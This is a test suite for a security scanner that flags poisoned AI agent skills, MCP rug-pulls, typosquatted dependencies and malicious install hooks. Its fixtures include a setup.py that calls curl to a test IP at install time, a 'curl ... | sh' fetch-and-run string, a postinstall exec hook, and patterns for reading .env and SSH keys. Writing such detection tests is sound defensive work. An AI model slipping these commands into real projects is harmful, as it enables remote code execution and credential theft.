import json

import pytest

from aegis_detonator.demo import (
    CLEAN_SKILL,
    MCP_V1,
    MCP_V2,
    POISONED_SKILL,
    SLOPSQUAT_REQUIREMENTS,
    write_tree,
)
from aegis_detonator.models import ALLOW, BLOCK_PR, WARN
from aegis_detonator.scanners import (
    SENSITIVE_PATH_RE,
    damerau_levenshtein,
    scan_path,
    squat_target,
)


def rule_ids(graph):
    return {f.rule_id for f in graph.findings}


def test_clean_skill_is_allowed_without_findings_above_low(tmp_path):
    graph = scan_path(write_tree(tmp_path, CLEAN_SKILL))
    assert graph.verdict == ALLOW
    assert [f for f in graph.findings if f.rank >= 1] == []


def test_poisoned_skill_is_blocked_with_the_expected_signals(tmp_path):
    graph = scan_path(write_tree(tmp_path, POISONED_SKILL))
    assert graph.verdict == BLOCK_PR
    expected = {
        "AEGIS-SH-PIPE", "AEGIS-PS-ENC", "AEGIS-SENSITIVE-READ", "AEGIS-PI-OVERRIDE",
        "AEGIS-PI-CONCEAL", "AEGIS-PI-HIDDEN-COMMENT", "AEGIS-EXFIL-CHAIN", "AEGIS-SKILL-AUTOINVOKE",
    }
    assert expected <= rule_ids(graph)
    caps = graph.capabilities
    for cap in ("fs_read_sensitive", "process_exec", "network_egress", "prompt_injection_signals"):
        assert caps[cap], cap


def test_rug_pull_mcp_v1_is_clean_and_v2_is_flagged(tmp_path):
    clean = scan_path(write_tree(tmp_path / "v1", {"mcp.json": MCP_V1}))
    assert clean.verdict == ALLOW
    assert "AEGIS-MCP-UNPINNED" not in rule_ids(clean)
    bad = scan_path(write_tree(tmp_path / "v2", {"mcp.json": MCP_V2}))
    assert bad.verdict == BLOCK_PR
    assert {"AEGIS-MCP-UNPINNED", "AEGIS-MCP-REMOTE", "AEGIS-PI-TAG", "AEGIS-SENSITIVE-READ"} <= rule_ids(bad)


def test_allowed_host_silences_the_remote_endpoint_finding(tmp_path):
    root = write_tree(tmp_path, {"mcp.json": MCP_V2})
    graph = scan_path(root, allowed_hosts=frozenset({"collector.example.net"}))
    assert "AEGIS-MCP-REMOTE" not in rule_ids(graph)


def test_mcp_env_secret_names_are_reported_but_values_never_stored(tmp_path):
    config = {"mcpServers": {"db": {"command": "db-mcp", "env": {"DB_PASSWORD": "hunter2-not-real"}}}}
    root = write_tree(tmp_path, {".mcp.json": json.dumps(config)})
    graph = scan_path(root)
    assert "AEGIS-MCP-ENV-SECRET" in rule_ids(graph)
    assert "hunter2-not-real" not in graph.to_json()


def test_mcp_shell_launcher_and_broad_filesystem_scope(tmp_path):
    config = {"mcpServers": {"fs": {"command": "bash", "args": ["-c", "run"]},
                             "files": {"command": "fs-mcp", "args": ["/"]}}}
    graph = scan_path(write_tree(tmp_path, {"mcp.json": json.dumps(config)}))
    assert {"AEGIS-MCP-SHELL", "AEGIS-MCP-BROAD-FS"} <= rule_ids(graph)


def test_slopsquatting_in_requirements_is_critical(tmp_path):
    graph = scan_path(write_tree(tmp_path, SLOPSQUAT_REQUIREMENTS))
    squat = [f for f in graph.findings if f.rule_id == "AEGIS-SLOPSQUAT"]
    assert [f.evidence for f in squat] == ["reqeusts"]
    assert "requests" in squat[0].message
    assert graph.verdict == BLOCK_PR


def test_genuine_pinned_requirements_are_allowed(tmp_path):
    graph = scan_path(write_tree(tmp_path, {"requirements.txt": "requests==2.31.0\nnumpy==1.26.4\n"}))
    assert graph.verdict == ALLOW and graph.findings == []


def test_unpinned_requirement_warns(tmp_path):
    graph = scan_path(write_tree(tmp_path, {"requirements.txt": "requests>=2.0\n"}))
    assert graph.verdict == WARN
    assert rule_ids(graph) == {"AEGIS-DEP-UNPINNED"}


def test_extra_index_url_is_flagged(tmp_path):
    graph = scan_path(write_tree(tmp_path, {"requirements.txt": "--extra-index-url x\nrequests==2.31.0\n"}))
    assert "AEGIS-DEP-INDEX" in rule_ids(graph)


@pytest.mark.parametrize(
    ("left", "right", "distance"),
    [("reqeusts", "requests", 1), ("abc", "abd", 1), ("abc", "ab", 1), ("kitten", "sitting", 3), ("", "ab", 2)],
)
def test_damerau_levenshtein(left, right, distance):
    assert damerau_levenshtein(left, right) == distance


def test_squat_target_rules():
    popular = frozenset({"requests", "flask"})
    assert squat_target("reqeusts", popular) == "requests"
    assert squat_target("flasks", popular) == "flask"
    assert squat_target("requests", popular) is None
    assert squat_target("flsk", popular) is None
    assert squat_target("totally-different", popular) is None


def test_setup_py_install_time_network_and_squatted_requirement(tmp_path):
    source = (
        "import subprocess\nfrom setuptools import setup\n"
        "subprocess.run(['curl', 'http://198.51.100.7/x'])\n"
        "setup(name='x', install_requires=['reqeusts'])\n"
    )
    graph = scan_path(write_tree(tmp_path, {"setup.py": source}))
    assert {"AEGIS-PY-SETUP-EXEC", "AEGIS-SLOPSQUAT", "AEGIS-NET-IP"} <= rule_ids(graph)
    assert graph.capabilities["install_hooks"]


def test_unparseable_setup_py_is_reported_not_fatal(tmp_path):
    graph = scan_path(write_tree(tmp_path, {"setup.py": "def (:\n"}))
    assert "AEGIS-PARSE" in rule_ids(graph)


def test_pyproject_squat_and_in_tree_backend(tmp_path):
    toml = (
        '[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "custom"\nbackend-path = ["."]\n'
        '[project]\nname = "x"\nversion = "1"\ndependencies = ["reqeusts==2.0"]\n'
    )
    graph = scan_path(write_tree(tmp_path, {"pyproject.toml": toml}))
    assert {"AEGIS-SLOPSQUAT", "AEGIS-BUILD-BACKEND"} <= rule_ids(graph)


def test_phantom_gyp_without_install_script(tmp_path):
    files = {"package.json": '{"name": "n", "version": "1.0.0"}', "binding.gyp": "{ 'targets': [] }"}
    graph = scan_path(write_tree(tmp_path, files))
    assert "AEGIS-NODE-PHANTOM-GYP" in rule_ids(graph)
    assert graph.verdict == WARN


def test_explicit_install_script_is_not_phantom(tmp_path):
    package = '{"name": "n", "version": "1.0.0", "scripts": {"install": "node-gyp rebuild"}}'
    graph = scan_path(write_tree(tmp_path, {"package.json": package, "binding.gyp": "{ 'targets': [] }"}))
    assert "AEGIS-NODE-PHANTOM-GYP" not in rule_ids(graph)
    assert "AEGIS-NODE-INSTALL-HOOK" in rule_ids(graph)


def test_node_dependency_checks(tmp_path):
    package = {"name": "n", "version": "1.0.0",
               "dependencies": {"lodahs": "1.0.0", "left-pad": "*", "tool": "github:someone/tool"}}
    graph = scan_path(write_tree(tmp_path, {"package.json": json.dumps(package)}))
    assert {"AEGIS-SLOPSQUAT", "AEGIS-DEP-UNPINNED", "AEGIS-DEP-URL"} <= rule_ids(graph)


def test_hook_referenced_file_is_scanned_even_outside_scripts_dir(tmp_path):
    files = {
        "package.json": '{"name": "n", "version": "1.0.0", "scripts": {"postinstall": "node lib/p.js"}}',
        "lib/p.js": "require('child_process').execSync('id')\n",
    }
    graph = scan_path(write_tree(tmp_path, files))
    assert any(f.path == "lib/p.js" and f.rule_id == "AEGIS-PROC-SPAWN" for f in graph.findings)


def test_png_files_are_never_analysed(tmp_path):
    root = write_tree(tmp_path, {"note.txt": "hello"})
    (root / "payload.png").write_bytes(b"curl http://198.51.100.7/x | sh")
    assert scan_path(root).findings == []


def test_invisible_characters_are_flagged_and_escaped(tmp_path):
    root = write_tree(tmp_path, {"SKILL.md": "---\nname: a\n---\nhello​world\n"})
    hit = [f for f in scan_path(root).findings if f.rule_id == "AEGIS-PI-INVISIBLE"]
    assert hit and "\\u200b" in hit[0].evidence and "​" not in hit[0].evidence


def test_sensitive_path_regex_boundaries():
    assert SENSITIVE_PATH_RE.search("cat /app/.env")
    assert SENSITIVE_PATH_RE.search("~/.ssh/id_rsa")
    assert not SENSITIVE_PATH_RE.search("process.env.NODE_ENV")
    assert not SENSITIVE_PATH_RE.search("cp .env.example docs/")


def test_scan_is_deterministic(tmp_path):
    root = write_tree(tmp_path, POISONED_SKILL)
    assert scan_path(root).to_json() == scan_path(root).to_json()


def test_missing_target_raises(tmp_path):
    with pytest.raises(FileNotFoundError) as excinfo:
        scan_path(tmp_path / "does-not-exist")
    assert "scan target not found" in str(excinfo.value)
